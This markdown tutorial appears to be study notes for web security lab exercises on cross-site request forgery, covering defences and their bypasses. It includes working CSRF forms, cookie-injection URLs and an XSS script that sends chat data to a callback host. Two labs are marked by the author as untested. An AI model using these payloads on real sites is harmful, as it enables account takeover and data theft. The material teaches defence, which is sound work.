[Home](../README.md) / [All topics](README.md) / Browser attacks

# Cross-site request forgery (CSRF)

> **In plain words:** Another website makes your browser do something on a site where you are logged in.

You're logged in to your bank. In another tab you open a page with cute cats. While you smile at the cats, the page quietly tells your bank to do something, and your browser helpfully adds your cookies. Rude, isn't it?

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [Labs: no defences](#labs-no-defences) · [How the attack is delivered](#how-the-attack-is-delivered) · [Common defences](#common-defences) · [Labs: bypassing CSRF tokens](#labs-bypassing-csrf-tokens) · [SameSite cookies](#samesite-cookies) · [Labs: bypassing Referer checks](#labs-bypassing-referer-checks) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (12)</b></summary>

1. [CSRF with no defences](#lab-csrf-with-no-defences)
2. [The check depends on the method](#lab-the-check-depends-on-the-method)
3. [The check runs only if a token is present](#lab-the-check-runs-only-if-a-token-is-present)
4. [The token is not tied to the session](#lab-the-token-is-not-tied-to-the-session)
5. [The token is tied to a different cookie](#lab-the-token-is-tied-to-a-different-cookie)
6. [The token is only copied into a cookie](#lab-the-token-is-only-copied-into-a-cookie)
7. [Bypass Lax with method override](#lab-bypass-lax-with-method-override)
8. [Bypass Strict with an on-site redirect](#lab-bypass-strict-with-an-on-site-redirect)
9. [Bypass Strict through a sibling domain](#lab-bypass-strict-through-a-sibling-domain)
10. [Bypass Lax with a newly issued cookie](#lab-bypass-lax-with-a-newly-issued-cookie)
11. [The check runs only if the header is present](#lab-the-check-runs-only-if-the-header-is-present)
12. [The check can be fooled](#lab-the-check-can-be-fooled)

</details>

## So, what is it?

The browser adds cookies to requests automatically. In a CSRF attack, a malicious page makes the victim's browser send a request to a site where they are logged in, so the site believes the victim asked for it.

## Impact: why should you care?

You didn't click anything, and still this happened:

- Actions performed as the victim
- Changed email address, password or profile
- Unwanted payments or purchases
- Changed or deleted data
- Misuse of the victim's permissions
- Loss of trust
- Compliance and financial problems

## Labs: no defences

You'll be the one with the cat page this time. Start with the lab that has no defences.

### Lab: CSRF with no defences

**Your goal:** Change the victim's email address.

**The method:** The request contains nothing secret, so any page can send it.

**Let's do it, step by step**

1. Log in and change your email address.
2. Find the request in Burp. Right-click and choose **Engagement tools > Generate CSRF PoC** (Burp Professional), or write it by hand:

```html
<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="anything@web-security-academy.net">
</form>
<script>document.forms[0].submit();</script>
```

3. Test it on yourself, then use a different email address.
4. Put it on the exploit server and deliver it.

## How the attack is delivered

- A link in an email or message that leads to the attacker's page
- Content placed on a popular site, such as in a comment

## Common defences

| Defence | How it works |
|---|---|
| CSRF token | A secret, unpredictable value that must be sent with each sensitive request |
| SameSite cookies | The browser limits when cookies go with requests from other sites |
| Referer check | The app checks which page sent the request. Weaker than a token |

## Labs: bypassing CSRF tokens

A token is a secret word that travels with the form:

```http
POST /my-account/change-email HTTP/1.1
Host: normal-website.com
Content-Type: application/x-www-form-urlencoded

csrf=EXAMPLE-TOKEN&email=example@normal-website.com
```

In every lab, the goal is to change the victim's email address.

### Lab: The check depends on the method

**Your goal:** Change the victim's email address.

**The method:** The token is checked for `POST` but not for `GET`.

**Let's do it, step by step**

1. Send the email change request to Repeater and change the token. It is refused.
2. Choose **Change request method**. The `GET` version works without a valid token.
3. Create a CSRF page from the `GET` request and deliver it.

### Lab: The check runs only if a token is present

**Your goal:** Change the victim's email address.

**The method:** No token, no check.

**Let's do it, step by step**

1. Change the token. The request fails.
2. Remove the whole `csrf` parameter, not just its value. The request works.
3. Create a page without the token and deliver it.

### Lab: The token is not tied to the session

**Your goal:** Change the victim's email address.

**The method:** The site accepts any token it has ever issued, including yours.

**Let's do it, step by step**

1. Log in as `carlos`, start an email change, copy the token and **drop** the request.
2. Log in as `wiener` in a private window and use that token. It works.
3. Get a fresh token from your own account and deliver:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="FRESH-UNUSED-TOKEN">
</form>
<script>document.forms[0].submit();</script>
```

### Lab: The token is tied to a different cookie

**Your goal:** Change the victim's email address.

**The method:** The token matches a `csrfKey` cookie, but that cookie has nothing to do with the session. If you can plant your cookie, your token works.

**Let's do it, step by step**

1. Copy the `csrfKey` cookie and the `csrf` token from your own account.
2. Use both in the other account's request. It works.
3. Notice that the search feature puts your text in a `Set-Cookie` header.
4. Use it to plant your cookie, then send the form:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="YOUR-TOKEN">
</form>
<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=YOUR-KEY%3b%20SameSite=None" onerror="document.forms[0].submit()">
```

### Lab: The token is only copied into a cookie

**Your goal:** Change the victim's email address.

**The method:** The site only checks that the cookie and the form value match. Any made-up word will do. This is called "double submit".

**Let's do it, step by step**

1. Change both values to the same text. The request is accepted.
2. Plant a fake cookie through the search feature and deliver:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="fake">
</form>
<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit();">
```

## SameSite cookies

SameSite decides whether a cookie goes with a request that starts on another site. Chrome has used `Lax` by default since 2021.

### Site and origin

| Term | Includes | Example |
|---|---|---|
| Site | Scheme, main domain and one level before it | `https://` and `example.com`, including its subdomains |
| Origin | Exact scheme, host name and port | `https://app.example.com:443` |

`http://app.example.com` and `https://app.example.com` count as different sites in most browsers.

### The three levels

| Level | When the cookie is sent from another site |
|---|---|
| `Strict` | Never |
| `Lax` | Only for `GET` requests when the user opens the page, such as by clicking a link |
| `None` | Always. Also needs `Secure` |

```http
Set-Cookie: session=EXAMPLE; SameSite=Strict
Set-Cookie: trackingId=EXAMPLE; SameSite=None; Secure
```

- `Strict` is the safest, but links from other sites open the page logged out.
- `None` suits cookies made for use on other sites, such as tracking cookies.
- A session cookie with `None` is worth investigating.

### Lab: Bypass Lax with method override

**Your goal:** Change the victim's email address.

**The method:** `Lax` cookies travel with a `GET` page visit, and the framework lets `_method` turn that into a `POST`.

**Let's do it, step by step**

1. Log in and change your email address. The request has no token.
2. Look at the login response. No SameSite value is set, so Chrome uses `Lax`.
3. In Repeater, change the request to `GET`. The server allows only `POST`.
4. Add `&_method=POST`. The server accepts it:

```http
GET /my-account/change-email?email=foo%40web-security-academy.net&_method=POST HTTP/1.1
```

5. Deliver a page that opens this address:

```html
<script>
document.location = "https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=pwned@web-security-academy.net&_method=POST";
</script>
```

### Lab: Bypass Strict with an on-site redirect

**Your goal:** Change the victim's email address.

**The method:** JavaScript on the site itself redirects the user, so the second request counts as same-site and carries the cookies.

**Let's do it, step by step**

1. Confirm that the email change has no token and works with `GET`.
2. Post a comment. The confirmation page redirects you using `postId`.
3. Change `postId` so that the redirect goes to the email change, and deliver:

```html
<script>
document.location = "https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40web-security-academy.net%26submit=1";
</script>
```

This doesn't work with server-side redirects, because the browser remembers that the request began on another site.

### Lab: Bypass Strict through a sibling domain

**Your goal:** Read the victim's chat history and log in as them.

**The method:** A subdomain counts as the same site. XSS there can open the chat's WebSocket with the victim's cookies.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Open the live chat. Its `GET /chat` handshake has no unpredictable token.
2. Look through the responses in Burp. A header reveals the sibling domain `cms-YOUR-LAB-ID.web-security-academy.net`.
3. Its login page repeats the username without encoding it. This gives you XSS, and it also works with `GET`.
4. Take this script and URL-encode all of it:

```html
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() { ws.send("READY"); };
ws.onmessage = function(event) {
  fetch('https://YOUR-COLLABORATOR', {method: 'POST', mode: 'no-cors', body: event.data});
};
</script>
```

5. Deliver a page that sends it as the username:

```html
<script>
document.location = "https://cms-YOUR-LAB-ID.web-security-academy.net/login?username=URL-ENCODED-SCRIPT&password=anything";
</script>
```

6. Poll **Collaborator**. The chat contains a password. Log in with it.

### Lab: Bypass Lax with a newly issued cookie

**Your goal:** Change the victim's email address.

**The method:** When a site sets no SameSite value, Chrome lets a brand-new cookie travel with cross-site `POST` requests for two minutes. So first make the site issue a new cookie.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Log in through the social login. The session cookie has no SameSite value.
2. See that opening `/social-login` gives you a new cookie without asking for a password.
3. Browsers block pop-ups without a click, so this page waits for one:

```html
<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="pwned@web-security-academy.net">
</form>
<p>Click anywhere on the page</p>
<script>
window.onclick = () => {
  window.open('https://YOUR-LAB-ID.web-security-academy.net/social-login');
  setTimeout(() => document.forms[0].submit(), 5000);
};
</script>
```

4. Deliver it.

## Labs: bypassing Referer checks

The `Referer` header says which page sent the request. The name is a historic misspelling. Pages can hide or change it, so it is a weak defence.

### Lab: The check runs only if the header is present

**Your goal:** Change the victim's email address.

**The method:** Tell the browser to send no `Referer` at all.

**Let's do it, step by step**

1. Change the `Referer`. The request fails.
2. Remove the header completely. The request works.
3. Add this line to the head of your CSRF page and deliver it:

```html
<meta name="referrer" content="no-referrer">
```

### Lab: The check can be fooled

**Your goal:** Change the victim's email address.

**The method:** The site only looks for its own name **somewhere** in the header, so put it in your address.

| Weak check | Bypass |
|---|---|
| Starts with the site name | `http://vulnerable-website.com.attacker-website.com/csrf-attack` |
| Contains the site name | `http://attacker-website.com/csrf-attack?vulnerable-website.com` |

**Let's do it, step by step**

1. In Repeater, confirm that this is accepted:

```http
Referer: https://arbitrary-incorrect-domain.net?YOUR-LAB-ID.web-security-academy.net
```

2. In your page's script, put the site name in the address:

```javascript
history.pushState("", "", "/?YOUR-LAB-ID.web-security-academy.net")
```

3. On the exploit server, add this header so that the full address is sent:

```http
Referrer-Policy: unsafe-url
```

4. Deliver the page.

## Mitigation: how do we fix it?

Let's make sure your site can tell a real request from a fake one:

- Use a CSRF token that is unpredictable, tied to the session and checked on every sensitive request.
- Set `SameSite=Lax` or `Strict` on session cookies.
- Never change data with `GET` requests.
- Ask for the password again before sensitive changes.

---

### Before you go

You've beaten tokens, SameSite and Referer checks. What if we need the victim to click? On to the magic trick.

Previous: [Dangling markup injection](22-dangling-markup.md) | Next: [Clickjacking](24-clickjacking.md)
